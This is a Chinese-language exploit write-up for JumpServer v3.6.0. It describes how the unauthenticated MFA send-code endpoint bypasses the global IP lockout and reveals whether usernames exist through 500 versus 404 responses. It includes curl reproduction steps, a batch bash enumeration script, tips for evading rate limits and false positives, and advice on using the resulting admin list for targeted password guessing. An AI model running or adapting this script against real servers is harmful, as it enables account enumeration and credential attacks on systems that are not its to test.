# JumpServer v3.6.0 未认证 MFA send-code：绕过全局 IP 登录锁 + 用户名枚举

- 类型：信息泄露（用户名枚举） + 安全控制绕过
- 等级：Low（信息比特级，但稳定、免认证、能突破目标唯一有效防护）
- 入口：`POST http://<host>:<port>/api/v1/authentication/mfa/send-code/`（**必须带尾斜杠**，不带为 301）
- 认证：无（`MFASendCodeApi` 的 `permission_classes=(AllowAny,)`）

## 1. 原理（源码依据，v3.6.0）

`apps/authentication/api/mfa.py`：视图只做

- `get_user_from_db` → 命中用户后仅 `check_mfa_is_block` → `MFABlockUtils`（键为 `(username, ip)`）；
- **从不调用 `LoginIpBlockUtil(ip)`**（全局按 IP 锁定，键为 `ip`）。

因此 `auth` 接口已被 `block_global_ip_login`（120 分钟）整体锁死时，本端点仍返回业务结果。

枚举 oracle 来自两条不同失败路径：

| 输入 | 命中分支 | 响应 |
|---|---|---|
| 已存在用户名（含 admin） | 进入 MFA 后端发送链路，链路本身报错 | `500 {"error":"Server internal error"}` |
| 全新不存在用户名 | `404` 分支，且顺带 `incr_mfa_failed_time` | `404 {"detail":"用户对象不存在","code":"object_does_not_exist"}` |

注意按源码「不支持的 type 应 400、实际 500」，说明存在用户恒 500 是**后端 MFA 发送链路故障**，不是参数问题；正因如此它才成为稳定的存在性信号。

## 2. 前置条件

- 无需任何账号 / Cookie / Token。
- 要演示「绕过锁定」需当前出口 IP 处于 `block_global_ip_login` 态：先用 1–2 次错误口令打 `/api/v1/authentication/auth/` 即可触发（该策略很激进）。
- 想只做枚举：端点能响应就行，锁定与否不影响结论，但同一 IP 上的 MFA 失败计数会累积。

## 3. 复现步骤

步骤 1 —— 确认锁定态（打 auth，预期 400）：

```bash
curl -s -w '\n[HTTP %{http_code}]\n' -X POST \
  'http://TARGET:PORT/api/v1/authentication/auth/' \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"x"}'
# {"error":"block_global_ip_login","msg":"IP 已被锁定 (请联系管理员解锁或 120 分钟后重试)"}  [HTTP 400]
```

步骤 2 —— 锁定期内探已知存在用户（预期 500，且**不**返回 block_global_ip_login）：

```bash
curl -s -w '\n[HTTP %{http_code}]\n' -X POST \
  'http://TARGET:PORT/api/v1/authentication/mfa/send-code/' \
  -H 'Content-Type: application/json' -d '{"username":"admin","type":"mfa"}'
# {"error": "Server internal error"}  [HTTP 500]
```

步骤 3 —— 同一时刻探一个全新随机名（预期 404）：

```bash
curl -s -w '\n[HTTP %{http_code}]\n' -X POST \
  'http://TARGET:PORT/api/v1/authentication/mfa/send-code/' \
  -H 'Content-Type: application/json' -d '{"username":"freshA26551","type":"mfa"}'
# {"detail": "用户对象不存在", "code": "object_does_not_exist"}  [HTTP 404]
```

步骤 4 —— 判定：

- `auth` 返回 `block_global_ip_login` 而 `send-code` 仍返回处理结果 ⇒ 绕过成立；
- 候选名两次探测「404 → 500」或首探即 500 ⇒ 存在；两次 404 ⇒ 不存在。

## 4. 批量脚本

```bash
#!/usr/bin/env bash
# 用法: ./jumpserver_enum.sh http://host:port names.txt
BASE="${1:?base url}"; LIST="${2:?names file}"
EP="$BASE/api/v1/authentication/mfa/send-code/"
probe() {  # $1=username -> 打印 code
  curl -s -o /dev/null -m 10 -w '%{http_code}' -X POST "$EP" \
    -H 'Content-Type: application/json' \
    -d "{\"username\":\"$(printf '%s' "$1" | sed 's/"/\\"/g')\",\"type\":\"mfa\"}"
}
while read -r u; do
  [ -z "$u" ] && continue
  c1=$(probe "$u"); sleep 3
  c2=$(probe "$u"); sleep 3
  case "$c1|$c2" in
    404\|404) v=absent ;;
    404\|500|500\|404|500\|500) v=EXISTS ;;
    *) v="unstable($c1|$c2)" ;;
  esac
  echo "$u	$v"
done < "$LIST"
```

## 5. 失败/误判的常见原因

1. **省了尾斜杠**：`/mfa/send-code` 返回 301，curl 不跟随即拿到 301 而非真实结论。
2. **同一个名字连打很多次**：`(username, ip)` 的 MFA 失败计数被打满后，连不存在名字也会 500，制造假阳性。→ 每个候选名只探 2 次；批量时名字不得重复。
3. **探得太快**：DRF 约 15s 出现 429 轻限速，隔 ≥2–3s 即可；撞 429 的样本要丢弃重测。
4. 换了出口 IP 会让 `MFABlockUtils` 的键变化，计数重置，之前的对比基线作废；一次枚举请固定出口。
5. `type` 传任意值（含非法值）行为一致，不必猜枚举值；`username` 缺省是 optional。

## 6. 影响与后续利用

- 把爆破面从「用户 × 口令」收敛为「MFA 管理员 × 口令」，配合 auth 端点的账号维度锁定（admin 错误 5 次锁 60 分钟）尤其有价值：先用本端点确定名单，再逐账号精准试口令。
- 副作用信息：存在用户对任意 `type` 恒 500 ⇒ 服务端 MFA 验证码链路本身坏了，admin 若已启用 MFA，拿到正确口令也会卡在二次验证。
- 同类可达端点 `mfa/verify/`、`connection-token/`、`access-keys/`、`super-connection-token/` 同样不受全局 IP 锁，但返 401 `not_authenticated`，无枚举价值。